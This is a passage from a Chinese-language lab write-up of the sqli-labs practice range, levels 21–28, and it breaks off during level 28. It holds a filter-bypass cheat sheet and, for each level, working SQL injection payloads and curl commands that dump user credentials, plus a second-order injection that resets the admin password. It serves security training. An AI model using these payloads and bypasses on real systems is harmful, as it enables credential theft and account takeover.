# sqli-labs 进阶篇（Less-21~37）全通关手写笔记 | 附源码分析+绕过思路

接上篇。翻到靶场第二页，画风明显变了：前面二十关基本是「找到注入点就能直接查」，从这里开始每关都塞了点过滤函数——有的删 `or` 和 `and`，有的把注释符和空格全抹掉，有的专门拦 `union select`，还有的用 GBK 宽字节转义来挡引号。二次注入和 HTTP 参数污染也在这段。我照样一边翻源码一边发请求，踩的坑比上篇多，最离谱的是第 24 关打完把 admin 密码改了、第 34 关在表单里老老实实输 `%df` 结果页面原样给我打印了出来。整理成笔记，方便自己复盘，也给同入门的朋友做个参考。

---

## 前置环境说明

- 环境跟上篇一致：phpStudy 本地 `http://sql/`，源码 `D:\bajiyubachang\phpstudy_pro\WWW\sqli-labs-master`，MySQL 5.7.26，主库 `security`。
- 工具除了浏览器、HackBar、Burp、F12，这篇特别依赖 **Burp 的 Repeater**（改请求头、改 POST 原始字节）和 **HackBar 的编码功能**（Base64、URL 编码）。
- 上篇开头那三套「爆库 → 爆表 → 爆列 → 爆值」模板这里照样能用，只是要按每关的过滤规则做改写。下面先给一张绕过速查表，后面每关的 payload 都是从它拼出来的。
- **约定**：地址栏里 `--+` 的 `+` 解成空格，`%23` 是 `#`，`%0b` 是垂直制表符，`%a0` 是不换行空格，`%df` 是 GBK 宽字节的前导字节。这些 `%xx` 在 HackBar / Burp 里要用「已编码」的形式填，别让工具二次编码。

---

## 本篇通用绕过速查表（放一起好查）

```text
【过滤 or / and，只替换一次】
  information_schema  →  infoorrmation_schema      （or 被删一次后还原）
  password            →  passwoorrd
  order by            →  oorrder by
  and                 →  aandnd  /  &&（URL 里写 %26%26）
  or                  →  oorr   /  ||（URL 里写 %7c%7c）
  !!! 坑：payload 里 && 若写在 URL 里必须编码成 %26%26，
      否则 & 会把 query string 切断，我第 25 关就栽在这。

【过滤空格 / 注释符】
  空格替代：%09(tab) %0a %0b %0c %0d %a0，或者干脆用括号 () 把语句包起来
  注释符 # / -- 被删时，改用「自己把引号闭合」收尾：
      ... union select 1,2,3 where '1'='1
      ... and '1'='1        （源码末尾那个 ' 会补上来，正好配成 '1'='1'）
      ... and ('1'='1       （带一层括号的闭合）
  !!! 坑：别用 -1，源码 /[--]/ 会把每个减号都删掉，用 999 / 100 这种正数。

【过滤 union / select 的固定大小写】
  uNion seLect  （源码只列了 union/UNION/Union、select/SELECT/Select，混合大小写不在表里）
  嵌套双写：ununion selection select → 删一次后剩 union select

【过滤 union\s+select 这个整体】
  union all select     （中间插个 all，正则就匹配不上）
  ununion selection select
  用 %0b 分隔而不是空格：union%0bselect 也常被 \s+ 吃掉，优先用 union all select

【GBK 宽字节】
  %df'  →  addslashes 把 ' 变成 \'（%5c%27），GBK 把 %df%5c 当成一个汉字，' 就逃逸了
  表名/库名字符串要避开单引号时，用十六进制：users → 0x7573657273
      ... where table_name=0x7573657273 and table_schema=database()
  !!! 坑：POST 表单里不能字面输 %df，浏览器会把它编成 %25df；
      得在 Burp 里改原始字节，或者直接发 %df 这种已编码序列。

【HTTP 参数污染 HPP】
  ?id=1&id=-1' union select ...%23
  WAF 取第一个 id（纯数字，放行），PHP 的 $_GET['id'] 取最后一个（真注入串）
```

---

## 逐关通关笔记

### 第 21 关：Cookie 注入，值做了 Base64

**1. 初见页面 & 初步判断**

跟上篇第 20 关一样是登录后读 Cookie，但 F12 里看到 `uname` 的值变成了一串 `YWRtaW4=`——明显是 Base64。我先拿 `admin` 编一下对比，确认是 `base64_encode($row1['username'])`。

**2. 源码审计**

```php
setcookie('uname', base64_encode($row1['username']), time()+3600);   // 写进去时编码
...
$cookee = $_COOKIE['uname'];
$cookee = base64_decode($cookee);                                     // 读出来时解码
$sql="SELECT * FROM users WHERE username=('$cookee') LIMIT 0,1";      // 漏洞行：(' ... ')
print_r(mysql_error());
```

编码只是障眼法，解完码还是原样拼进 SQL，而且闭合从 20 关的 `'` 变成了 `')`。

**3. 漏洞核心原因**

Base64 不是防护，只是传输格式。服务端 `base64_decode` 之后照样把可控字符串拼进查询，我只要把 payload 先编码再塞进 Cookie 就行。

**4. 最终 Payload & 复现步骤**

试错：先 `admin'` 编码发过去，页面报错，再从报错里的括号确认是 `')`。然后整套一条龙：

```text
# 每一行都要先 Base64 编码，再填进 Cookie: uname=<编码后>
-1') union select 1,2,3#
-1') union select 1,database(),version()#
-1') union select 1,user(),@@datadir#
-1') union select 1,2,group_concat(schema_name) from information_schema.schemata#
-1') union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'#
-1') union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'#
-1') union select 1,group_concat(username),group_concat(password) from security.users#
```

成功现象：`Your Login name:2 / Your Password:3 / Your ID:1`，换成第二条就是 `security / 5.7.26`，全套都能出。

![image-20261227200523898](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227200523898.png)

![image-20261227200606865](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227200606865.png)

**我这边怎么验的**

```bash
P=$(printf "%s" "-1') union select 1,database(),version()#" | base64 -w0)
curl -s -b "uname=$P" "http://sql/Less-21/" | grep -o "Your Login name:[^<]*"
# Your Login name:security
```

脚本里我用 Python 的 `base64.b64encode` 再 `urllib.parse.quote` 包一层，避免 `+` `/` `=` 把 Cookie 头弄坏。

![image-20261227201604587](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227201604587.png)

**在浏览器里怎么操作**

先正常登录一次拿到 Cookie。然后 F12 → Console 里直接用 `btoa("-1') union select 1,database(),version()#")` 拿到编码串，再执行 `document.cookie="uname=" + encodeURIComponent(那个串); location.reload()`。或者 HackBar 里选中 payload → Encoding → Base64 Encode，把结果粘到 Application → Cookies 的 `uname` 值里刷新。Burp Repeater 里改 `Cookie:` 头最直接。

**5. 本关复盘 & 踩坑记录**

坑是编码后那几个 `+` 和 `=`：直接塞进 Cookie 头，PHP 会把 `+` 解成空格，Base64 就废了，必须再 URL 编码一次。以后凡是「Cookie 里带编码」，一律按「先 Base64、再 URL 编码」两步走。

---

### 第 22 关：Cookie Base64 + 双引号闭合

**1. 初见页面 & 初步判断**

和 21 关一样，只是 `base64_decode` 之后多了一行双引号包裹。

**2. 源码审计**

```php
$cookee = base64_decode($cookee);
$cookee1 = '"'. $cookee. '"';                    // 二次包裹成 "..."
$sql="SELECT * FROM users WHERE username=$cookee1 LIMIT 0,1";   // 拼进去是 username="..."
```

**3. 漏洞核心原因**

同 21 关，闭合换成 `"`。

**4. 最终 Payload & 复现步骤**

```text
# 同样每行先 Base64 编码再填 Cookie
-1" union select 1,2,3#
-1" union select 1,database(),version()#
-1" union select 1,user(),@@datadir#
-1" union select 1,2,group_concat(schema_name) from information_schema.schemata#
-1" union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'#
-1" union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'#
-1" union select 1,group_concat(username),group_concat(password) from security.users#
```

**我这边怎么验的**

```bash
P=$(printf "%s" '-1" union select 1,database(),version()#' | base64 -w0)
curl -s -b "uname=$P" "http://sql/Less-22/" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

和 21 关完全一样，F12 Console 用 `btoa('-1" union select 1,database(),version()#')`，再写进 Cookie 刷新。

**5. 本关复盘 & 踩坑记录**

21、22 是一对，我打完 21 顺手把 `')` 换成 `"` 就过了。记一笔：看到 `$cookee1 = '"'.$cookee.'"'` 这种二次拼接，闭合符跟着它走，别盯着 `$sql` 那行。

---

### 第 23 关：注释符被过滤，得自己把引号合上

**1. 初见页面 & 初步判断**

`?id=1'` 报错，但一加 `--+` 或 `%23`，页面还是报错。翻源码才发现注释符被删了。这关的难点不是注入，是「怎么收尾」。

**2. 源码审计**

```php
$reg = "/#/";  $reg1 = "/--/";  $replace = "";
$id = preg_replace($reg,  $replace, $id);     // 删掉 #
$id = preg_replace($reg1, $replace, $id);     // 删掉 --
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
print_r(mysql_error());
```

注意 `/--/` 会把每个单独的减号都删掉，所以 `-1` 这种写法也别用，拿 `999` 或 `0` 代替。

**3. 漏洞核心原因**

注释没了，但 SQL 末尾那个 `'` 还在。我只要让注入串自己带一个能配对的引号，比如末尾接 `and '1'='1`（源码补上最后的 `'` 就成了 `'1'='1'`），或者 `where '1'='1`，语句就合法了。

**4. 最终 Payload & 复现步骤**

试错：我先试了 `-1' union select 1,2,3--+`，报错；去掉注释改成 `... 3 and '1'='1`，页面回 `Your Login name:2 / Your Password:1`（第 3 位变成了布尔表达式的结果 1），说明闭合成功。之后把数据放在第 2 列，用 `where '1'='1` 收尾：

```sql
?id=0' union select 1,2,3 where '1'='1
?id=-1' union select 1,database(),version() where '1'='1
?id=0' union select 1,group_concat(schema_name),3 from information_schema.schemata where '1'='1
?id=0' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security' and '1'='1
?id=0' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users' and table_schema='security' and '1'='1
?id=0' union select 1,group_concat(username),group_concat(password) from security.users where '1'='1
?id=1' and extractvalue(1,concat(0x7e,(select database()),0x7e)) and '1'='1
```

成功现象：`information_schema,aa,...` 出现在 `Your Login name`，`emails,referers,uagents,users` 和 `id,username,password` 都能拿到，报错注入那条出 `XPATH syntax error: '~security~'`。

![image-20261227202005363](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227202005363.png)

![image-20261227202034126](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227202034126.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-23/?id=0%27%20union%20select%201,group_concat(table_name),3%20from%20information_schema.tables%20where%20table_schema=%27security%27%20and%20%271%27=%271" | grep -o "Your Login name:[^<]*"
```

![image-20261227202106746](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227202106746.png)

**在浏览器里怎么操作**

地址栏直接敲 `http://sql/Less-23/?id=0' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security' and '1'='1`。**别加 `--+`，也别加 `#`**，加了反而被删得乱七八糟。HackBar 里改参数时同样注意末尾那个 `and '1'='1` 不能漏，括号引号要配平。

**5. 本关复盘 & 踩坑记录**

我一开始死活想在结尾补注释，试了 `%23`、`--+`、`;%00` 都不顺。后来看清 `/--/` 连单个减号都删，才转去「自己闭合引号」。这关给我养成的习惯是：过滤注释符不代表没法治，回头检查 SQL 里还剩几个引号，用 `and '1'='1` 或 `where '1'='1` 把它们配平就行。

---

### 第 24 关：二次注入，注册一个带引号的用户名

**1. 初见页面 & 初步判断**

这关是个完整的小系统：注册、登录、登录后改密码。我先把三个页面的表单都点了一遍，注意到注册时用户名被转义了，但改密码页面是从 session 里直接读用户名——这就有戏了。

**2. 源码审计**

```php
// login_create.php 注册
$username= mysql_escape_string($_POST['username']);        // 入库前转义
$sql = "insert into users ( username, password) values(\"$username\", \"$pass\")";
// pass_change.php 改密
$curr_pass= mysql_real_escape_string($_POST['current_password']);
$pass= mysql_real_escape_string($_POST['password']);
$sql = "UPDATE users SET PASSWORD='$pass' where username='$username' and password='$curr_pass' ";
                                    // ^^^^^^^^^^ 漏洞行：username 来自 session，没转义
```

`pass_change.php` 里的 `$username` 是 `$_SESSION['username']`，登录时从数据库读出来的原样值。注册时转义只是为了安全地把 `'` 存进去，取出来用的时候却没再转义——这就是二次注入的经典形状：存的时候干净，用的时候脏。

**3. 漏洞核心原因**

我注册用户名 `admin'#`，数据库里存的就是这个字符串（转义只在 INSERT 那一刻生效）。等我用这个账号登录、去改密码时，SQL 变成：

```sql
UPDATE users SET PASSWORD='新密码' where username='admin'#' and password='旧密码'
```

`#` 把后面的 `and password=...` 全注释了，条件只剩 `username='admin'`，于是**改的是 admin 的密码**，不是我这个账号的。

**4. 最终 Payload & 复现步骤**

```text
第 1 步 注册（Less-24/login_create.php）
  username=admin'#   password=test123   re_password=test123   submit=Register
第 2 步 用这个账号登录（Less-24/login.php）
  login_user=admin'#  login_password=test123  mysubmit=Login
第 3 步 在「修改密码」页提交（Less-24/pass_change.php）
  current_password=test123   password=SECOND_ORDER_OK   re_password=SECOND_ORDER_OK   submit=Submit
第 4 步 拿 admin / SECOND_ORDER_OK 去登录，验证密码确实被改了
```

**我这边怎么验的**

```bash
# 注册
curl -s -X POST "http://sql/Less-24/login_create.php" \
  --data-urlencode "username=admin'#" --data-urlencode "password=test123" \
  --data-urlencode "re_password=test123" --data-urlencode "submit=Register" -c /tmp/c24.txt -o /dev/null
# 登录（带同一份 Cookie）
curl -s -X POST "http://sql/Less-24/login.php" -b /tmp/c24.txt -c /tmp/c24.txt \
  --data-urlencode "login_user=admin'#" --data-urlencode "login_password=test123" \
  --data-urlencode "mysubmit=Login" -o /dev/null
# 改密
curl -s -X POST "http://sql/Less-24/pass_change.php" -b /tmp/c24.txt \
  --data-urlencode "current_password=test123" --data-urlencode "password=SECOND_ORDER_OK" \
  --data-urlencode "re_password=SECOND_ORDER_OK" --data-urlencode "submit=Submit" | grep -o "Password successfully updated"
# 查库核对
mysql -uroot -p123456 -D security -e "SELECT id,username,password FROM users WHERE username='admin';"
# 8  admin  SECOND_ORDER_OK
```

页面回的是 `Password successfully updated`，数据库里 admin 的密码真变成了 `SECOND_ORDER_OK`。我立刻用 MySQL 客户端把 admin 改回 `admin`，并把 `admin'#` 这个测试账号删掉，不然后面关卡全受影响。

**在浏览器里怎么操作**

正常用浏览器走一遍就行：点「New User click here?」进注册页，用户名填 `admin'#`，密码两遍填 `test123`，提交；回登录页用这个账号登录；进登录后的改密页，当前密码 `test123`、新密码随便填一个（比如 `hacked`），提交。然后**新开一个隐私窗口**用 `admin` + 你刚设的新密码登录，能进去就说明成了。做完记得回数据库把 admin 密码改回 `admin`、删掉 `admin'#` 这个账号。

**5. 本关复盘 & 踩坑记录**

坑有两个：一是登录这一步也得用 `admin'#` 这个「坏用户名」，我第一次拿 admin 去登录，session 里是干净的 admin，改密自然只改自己；二是这关会真改数据，我打完没立刻恢复，后面几关的登录全乱了，排查了好一阵才想起是它。以后凡是「注册 → 登录 → 改密」这种链路，重点看**数据从库里取出来后有没有二次转义**，并且跑完立刻恢复。

---

### 第 25 关：过滤 or / and，但只删一次

**1. 初见页面 & 初步判断**

`?id=1'` 报错，加 `--+` 能用。可一写 `information_schema` 就报错——页面上那句 `Hint: Your Input is Filtered with following result:` 把过滤后的字符串打出来了，我一看，`information_schema` 变成了 `infmation_schema`，中间那个 `or` 被吃掉了。

**2. 源码审计**

```php
function blacklist($id){
  $id= preg_replace('/or/i',"", $id);      // 漏洞行：只替换一次、不递归，且大小写不敏感
  $id= preg_replace('/AND/i',"", $id);
  return $id;
}
$id= blacklist($id);
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**3. 漏洞核心原因**

`preg_replace` 默认只扫一遍，把 `or` 删掉后不会回头再检查剩下的字符串。我在 `or` 中间再塞一个 `or`，写成 `infoorrmation_schema`，过滤后正好还原成 `information_schema`。同理 `password` → `passwoorrd`、`and` → `aandnd`。页面把过滤结果回显出来，反倒成了我调 payload 的调试器。

**4. 最终 Payload & 复现步骤**

```sql
?id=-1' union select 1,database(),version()#
?id=-1' union select 1,user(),@@datadir#
?id=-1' union select 1,2,group_concat(schema_name) from infoorrmation_schema.schemata#
?id=-1' union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security'#
?id=-1' union select 1,2,group_concat(column_name) from infoorrmation_schema.columns where table_name='users' aandnd table_schema='security'#
?id=-1' union select 1,group_concat(username),group_concat(passwoorrd) from security.users#
?id=1' || updatexml(1,concat(0x7e,(select group_concat(username,0x3a,passwoorrd) from security.users),0x7e),1) || '1'='1
?id=1' anandd 1=1#      （万能密码式验证，页面回显会显示过滤后变成 and 1=1）
```

成功现象：`security / 5.7.26`、`information_schema,aa,...`、`emails,referers,uagents,users`、`id,username,password`、`Dumb:Dumb,...` 全部拿到。

![image-20261227204524833](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227204524833.png)



**我这边怎么验的**

```bash
curl -s "http://sql/Less-25/?id=-1%27%20union%20select%201,2,group_concat(table_name)%20from%20infoorrmation_schema.tables%20where%20table_schema=%27security%27%23" | grep -o "Your Password:[^<]*"
```

![image-20261227204630379](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227204630379.png)

**在浏览器里怎么操作**

地址栏 `http://sql/Less-25/?id=-1' union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security'--+`。HackBar 里改参数后，记得看页面底部 `Hint: Your Input is Filtered with following result:` 那行，它会告诉你实际进 SQL 的是什么，比猜快得多。

> 双写绕过的思路参考了 [SQLi-LABS通关攻略【26-30关】/ CSDN](https://blog.csdn.net/qq_65852138/article/details/141527701) 与 [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up)。

**5. 本关复盘 & 踩坑记录**

最大的坑是 `&&`：我图省事写了 `where table_name='users' && table_schema='security'`，URL 里裸的 `&` 直接把 query string 切成两段，页面报语法错。改成 `%26%26` 或者干脆双写 `aandnd` 就好了。以后凡是要用 `&&`，先想一下它在 URL 里是不是得编码。

---

### 第 25a 关：数字型，同样过滤，没有报错回显

**1. 初见页面 & 初步判断**

和 25 关的过滤一样，但 `mysql_error()` 被注释，页面只剩登录名密码两行。数字型，不用闭合引号。

**2. 源码审计**

```php
$id= blacklist($id);                         // 同样删 or / and
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
//print_r(mysql_error());                   // 报错没了
```

**3. 漏洞核心原因**

过滤没变，只是少了报错通道。联合查询照样能回显，所以不用上盲注也能拿数据；真要玩盲注就按布尔走着。

**4. 最终 Payload & 复现步骤**

```sql
?id=1 anandd 1=1#        → 有回显
?id=1 anandd 1=2#        → 无回显
?id=-1 union select 1,database(),version()#
?id=-1 union select 1,2,group_concat(schema_name) from infoorrmation_schema.schemata#
?id=-1 union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security'#
?id=-1 union select 1,2,group_concat(column_name) from infoorrmation_schema.columns where table_name='users' aandnd table_schema='security'#
?id=-1 union select 1,group_concat(username),group_concat(passwoorrd) from security.users#
```

![image-20261227204809892](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227204809892.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-25a/?id=-1%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
# Your Login name:security
```

![image-20261227204830086](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227204830086.png)

**在浏览器里怎么操作**

地址栏 `http://sql/Less-25a/?id=-1 union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security'--+`。这关不看报错，只看 `Your Login name` / `Your Password` 两行有没有内容。

**5. 本关复盘 & 踩坑记录**

25 和 25a 的差别只在闭合和有无报错，过滤规则一模一样。我打到这里已经养成习惯：先 diff 两关源码，只改真正不同的那几行。

---

### 第 26 关：空格、注释、斜杠全被删，用报错注入硬闯

**1. 初见页面 & 初步判断**

`?id=1'` 能闭合，但一写空格就被吃掉，页面上 `Hint` 那行显示我输入的 `union select` 变成了 `unionselect`。注释符、斜杠也全被删。这关我卡了挺久。

**2. 源码审计**

```php
$id= preg_replace('/or/i',"", $id);
$id= preg_replace('/and/i',"", $id);
$id= preg_replace('/[\/\*]/',"", $id);      // 删 / 和 *
$id= preg_replace('/[--]/',"", $id);        // 删每个减号
$id= preg_replace('/[#]/',"", $id);         // 删 #
$id= preg_replace('/[\s]/',"", $id);        // 删所有空白
$id= preg_replace('/[\/\\\\]/',"", $id);    // 删反斜杠
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
print_r(mysql_error());                     // 报错还在，这是唯一活路
```

**3. 漏洞核心原因**

过滤很凶，但报错通道没关。我的思路是：**完全不用空格**（用括号把语句包起来）、**不用注释符**（用 `|| '1'='1` 把引号配平）、**不用 or/and**（写成 `||`）。报错函数里所有子查询都用 `select(xxx)from(xxx)where(xxx)` 这种括号写法，就能绕开空格过滤。

**4. 最终 Payload & 复现步骤**

试错：我先试 `%a0`、`%0b`、`%09` 当空格，联合查询全报语法错；转去报错注入，把空格全换成括号才通。

```text
?id=1'||extractvalue(1,concat(0x7e,(select(database())),0x7e))||'1'='1
?id=1'||extractvalue(1,concat(0x7e,(select(group_concat(schema_name))from(infoorrmation_schema.schemata)),0x7e))||'1'='1
?id=1'||updatexml(1,concat(0x7e,(select(group_concat(table_name))from(infoorrmation_schema.tables)where(table_schema=database())),0x7e),1)||'1'='1
?id=1'||updatexml(1,concat(0x7e,(select(group_concat(column_name))from(infoorrmation_schema.columns)where(table_name=0x7573657273)),0x7e),1)||'1'='1
?id=1'||updatexml(1,concat(0x7e,(select(group_concat(username,0x3a,passwoorrd))from(security.users)),0x7e),1)||'1'='1
```

注意 `information_schema` 和 `password` 还得按 25 关那样双写，表名 `users` 用 `0x7573657273` 十六进制避开单引号。成功现象：`XPATH syntax error: '~security~'`、`~information_schema,aa,...~`、`~emails,referers,uagents,users~`、`~id,username,password~`、`~Dumb:Dumb,...~` 全都出来了。

![image-20261227204926600](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227204926600.png)

> 空格与注释全被删时改用 `||` + 括号的思路，参考了 [Sqlilabs通关笔记(25-28)绕过注入 / bbkali](https://bbkali.github.io/2020/01/07/Sqlilabs通关笔记(25-28)绕过注入/) 与 [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up)。

**我这边怎么验的**

```bash
curl -s "http://sql/Less-26/?id=1%27%7c%7cextractvalue(1,concat(0x7e,(select(database())),0x7e))%7c%7c%271%27=%271" | grep -o "XPATH syntax error[^<]*"
```

URL 里 `||` 我写成 `%7c%7c`，避免工具对竖线做多余处理。

**在浏览器里怎么操作**

地址栏 `http://sql/Less-26/?id=1'||extractvalue(1,concat(0x7e,(select(database())),0x7e))||'1'='1`，页面上方那行黄色报错就是结果。HackBar 里改参数时别勾「自动编码空格」，这关一个空格都不能有；想试 `%a0` 那类替代也行，但我实测括号写法最稳。

**5. 本关复盘 & 踩坑记录**

坑在「空格替代」不是万能的：`%a0` / `%0b` 在这台 PHP 上仍被 `[\s]` 吃掉，联合查询全灭。真正救场的是「报错注入 + 全括号」，连 `from` 前后都不留空格。以后遇到把空格删光的过滤，先别急着找编码替代，试试能不能把整条语句改写成不需要空格的形态。

---

### 第 26a 关：同样过滤，闭合 `')`，没有报错回显

**1. 初见页面 & 初步判断**

过滤规则和 26 关一字不差，但 `print_r(mysql_error())` 被注释，且闭合是 `')`。所以报错注入用不了，只能布尔盲注。

**2. 源码审计**

```php
$id= blacklist($id);                        // 同 26 关：or/and/注释/空格/斜杠全删
$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";
//print_r(mysql_error());                  // 报错关了
```

**3. 漏洞核心原因**

没有报错、没有回显位，但查询结果有没有会决定页面是否显示 `Dumb / Dumb`。用 `&&`（编码成 `%26%26`）把猜测条件挂上去，就能一位位问。

**4. 最终 Payload & 复现步骤**

```text
?id=1')%26%26(length(database())=8)%26%26('1        → 有回显
?id=1')%26%26(length(database())=9)%26%26('1        → 无回显
?id=1')%26%26(left(database(),1)='s')%26%26('1
?id=1')%26%26(ascii(substr((select(group_concat(table_name))from(infoorrmation_schema.tables)where(table_schema=database())),1,1))>100)%26%26('1
?id=1')%26%26(ascii(substr((select(group_concat(username,0x3a,passwoorrd))from(security.users)),1,1))>64)%26%26('1
```

**我这边怎么验的**

```bash
curl -s "http://sql/Less-26a/?id=1%27%29%26%26(length(database())=8)%26%26%28%271" | grep -c "Your Login name"   # 1
curl -s "http://sql/Less-26a/?id=1%27%29%26%26(length(database())=9)%26%26%28%271" | grep -c "Your Login name"   # 0
```

![image-20261227205130939](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205130939.png)

本机真条件有回显、假条件空白，判据干净。我第一版用了 `||`，结果 `'1'` 是真值把整个条件短路成恒真，真假都出 Dumb，换成 `&&` 才对。

**在浏览器里怎么操作**

地址栏 `http://sql/Less-26a/?id=1')%26%26(length(database())=8)%26%26('1`，看页面有没有 `Your Login name:Dumb`。`%26%26` 千万别写成裸 `&&`，浏览器会当成参数分隔符。

**5. 本关复盘 & 踩坑记录**

又是 `or`/`||` 短路的坑：布尔盲注的条件必须挂在 `and` / `&&` 上，挂 `||` 等于没问。这跟上篇第 9 关超时那次是同一类错误，记第二遍了。

---

### 第 27 关：union / select 的固定大小写被删

**1. 初见页面 & 初步判断**

`Hint` 显示 `union` 和 `select` 被删得干干净净，注释符和空格也没了。翻 blacklist 发现它列的是 `union / UNION / Union` 和 `select / SELECT / Select` 这几种写法——**混合大小写不在名单里**。

**2. 源码审计**

```php
$id= preg_replace('/[ +]/',"", $id);        // 删空格和加号
$id= preg_replace('/union/s',"", $id);
$id= preg_replace('/select/s',"", $id);
$id= preg_replace('/UNION/s',"", $id);
$id= preg_replace('/SELECT/s',"", $id);
$id= preg_replace('/Union/s',"", $id);      // 只列了首字母大写
$id= preg_replace('/Select/s',"", $id);
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
print_r(mysql_error());
```

**3. 漏洞核心原因**

黑名单是穷举大小写组合，不是 `/i` 不区分大小写。`uNion`、`seLect` 这种「第二字母大写」的写法一个都不匹配，直接放行。空格用 `%09`（tab）代替，源码只删 `[ +]`，tab 不在里面。注释符没了，末尾用 `and '1'='1` 把引号配平。

**4. 最终 Payload & 复现步骤**

```text
?id=999'%09uNion%09seLect%091,2,3%09and%09'1
?id=999'%09uNion%09seLect%091,database(),3%09and%09'1
?id=999'%09uNion%09seLect%091,group_concat(schema_name),3%09from%09information_schema.schemata%09where%09'1'='1
?id=999'%09uNion%09seLect%091,group_concat(table_name),3%09from%09information_schema.tables%09where%09table_schema=database()%09and%09'1
?id=999'%09uNion%09seLect%091,group_concat(column_name),3%09from%09information_schema.columns%09where%09table_name=0x7573657273%09and%09'1
?id=999'%09uNion%09seLect%091,group_concat(username),group_concat(password)%09from%09security.users%09where%09'1'='1
?id=1'%09%7c%7c%09extractvalue(1,concat(0x7e,(select(database())),0x7e))%09%7c%7c%09'1
```

用 `999` 不用 `-1`，因为 `/[--]/` 会把减号删掉。成功现象：`Your Login name:security`、`emails,referers,uagents,users`、`XPATH syntax error: '~security~'` 都出来了。

![image-20261227205351033](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205351033.png)

![image-20261227205419565](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205419565.png)

> 大小写混合绕 `union/select` 黑名单的思路参考了 [SQLi-LABS通关攻略【26-30关】/ CSDN](https://blog.csdn.net/qq_65852138/article/details/141527701) 与 [sqli-lab靶场学习八 Less26-28 / JAY.LIN](https://tech-blogs.web.app/2025-03-12-146082278/)。

**我这边怎么验的**

```bash
curl -s "http://sql/Less-27/?id=999%27%09uNion%09seLect%091,database(),3%09and%09%271" | grep -o "Your Login name:[^<]*"
```

![image-20261227205453423](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205453423.png)

**在浏览器里怎么操作**

地址栏 `http://sql/Less-27/?id=999'%09uNion%09seLect%091,database(),3%09and%09'1`。`%09` 是 tab 的 URL 编码，在地址栏里直接写这三个字符即可，别让 HackBar 把它解成真空格——解成空格就被删了。

**5. 本关复盘 & 踩坑记录**

坑是空格替代：`%09` 能过是因为源码只写了 `[ +]`，我试 `%a0` 反而不稳。另一个坑是 `999` 代替 `-1`，减号被 `/[--]/` 吃掉这事儿在 23、26 关已经遇到过。以后看到黑名单先逐条读正则，别只看注释里那句「strip out spaces」。

---

### 第 27a 关：双引号闭合，其余同 27 关

**1. 初见页面 & 初步判断**

过滤和 27 关一样，闭合换成 `"`，报错回显被注释了（但联合查询还能出数据）。

**2. 源码审计**

```php
$id = '"' .$id. '"';                       // 双引号二次包裹
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
//print_r(mysql_error());
```

**3. 漏洞核心原因**

大小写混合照样能绕黑名单，只是闭合串从 `'` 变 `"`，末尾配平改成 `"1`。

**4. 最终 Payload & 复现步骤**

```text
?id=999"%09uNion%09seLect%091,2,3%09and%09"1
?id=999"%09uNion%09seLect%091,database(),3%09and%09"1
?id=999"%09uNion%09seLect%091,group_concat(schema_name),3%09from%09information_schema.schemata%09where%09"1"="1
?id=999"%09uNion%09seLect%091,group_concat(table_name),3%09from%09information_schema.tables%09where%09table_schema=database()%09and%09"1
?id=999"%09uNion%09seLect%091,group_concat(column_name),3%09from%09information_schema.columns%09where%09table_name=0x7573657273%09and%09"1
?id=999"%09uNion%09seLect%091,group_concat(username),group_concat(password)%09from%09security.users%09where%09"1"="1
```

**我这边怎么验的**

```bash
curl -s "http://sql/Less-27a/?id=999%22%09uNion%09seLect%091,database(),3%09and%09%221" | grep -o "Your Login name:[^<]*"
# Your Login name:security
```

**在浏览器里怎么操作**

地址栏 `http://sql/Less-27a/?id=999"%09uNion%09seLect%091,database(),3%09and%09"1`。和 27 关只差引号和末尾配平。

**5. 本关复盘 & 踩坑记录**

27a 没报错回显，所以报错注入那条用不了，但联合查询照常出数据——我一开始以为「没报错就没法玩」，白担心了。判据要看页面有没有 `Your Login name`，不是看有没有红字。

---

### 第 28 关：只过滤 `union\s+select` 这个整体

**1. 初见页面 & 初步判断**

`Hint` 里 `union select` 被整段删了，但单独写 `union` 或 `select` 没事。翻 blacklist 果然只拦 `union\s+select` 这个组合。

**2. 源码审计**

```php
$id= preg_replace('/[\/\*]/',"", $id);
$id= preg_replace('/[--]/',"", $id);
$id= preg_replace('/[#]/',"", $id);
$id= preg_replace('/[ +]/',"", $id);
